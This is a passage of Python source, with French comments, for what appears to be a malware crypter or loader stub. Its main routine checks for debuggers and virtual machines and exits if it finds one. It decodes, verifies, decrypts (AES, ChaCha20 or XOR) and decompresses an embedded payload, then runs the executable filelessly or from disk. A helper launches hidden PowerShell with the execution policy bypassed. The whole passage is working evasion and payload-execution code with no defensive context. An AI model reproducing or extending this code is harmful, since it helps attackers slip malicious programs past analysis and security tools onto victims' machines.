    startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    startupinfo.wShowWindow = 0
    subprocess.run(
        ["powershell.exe", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-Command", ps_script],
        startupinfo=startupinfo,
        creationflags=subprocess.CREATE_NO_WINDOW
    )

def main():
    if _CONFIG["delay"] > 0:
        time.sleep(_CONFIG["delay"])
    
    if _CONFIG["anti_debug"] and _check_debugger():
        sys.exit(1)
    
    if _CONFIG["anti_vm"] and _check_vm():
        sys.exit(1)
    
    # Decoder le payload
    encrypted_data = base64.b64decode(_PAYLOAD)
    
    # Verification d'integrite
    if _CONFIG["integrity_check"]:
        stored_hash = encrypted_data[-32:]
        payload_data = encrypted_data[:-32]
        computed_hash = hashlib.sha256(payload_data).digest()
        if not hmac.compare_digest(stored_hash, computed_hash):
            sys.exit(1)
        encrypted_data = payload_data
    
    # Dechiffrement
    if _PASSWORD:
        key = _derive_key(_PASSWORD.encode(), _SALT, _CONFIG["pbkdf2_iterations"])
        actual_encrypted = encrypted_data[len(_SALT):]
        if _CONFIG["encryption"] == "aes":
            decrypted = _decrypt_aes(actual_encrypted, key)
        elif _CONFIG["encryption"] == "chacha20":
            decrypted = _decrypt_chacha20(actual_encrypted, key)
        else:
            extended_key = hashlib.sha256(key * 2).digest() + hashlib.sha256(key[::-1] * 2).digest()
            decrypted = bytes(b ^ extended_key[i % len(extended_key)] for i, b in enumerate(actual_encrypted))
    else:
        decrypted = encrypted_data
    
    # Decompression
    if _CONFIG["compression"] != "none":
        exe_data = _decompress(decrypted, _CONFIG["compression"], _CONFIG["compression_layers"])
    else:
        exe_data = decrypted
    
    # Execution
    if _CONFIG["fileless"]:
        _execute_fileless(exe_data)
    else:
        _execute_standard(exe_data)

if __name__ == "__main__":
    main()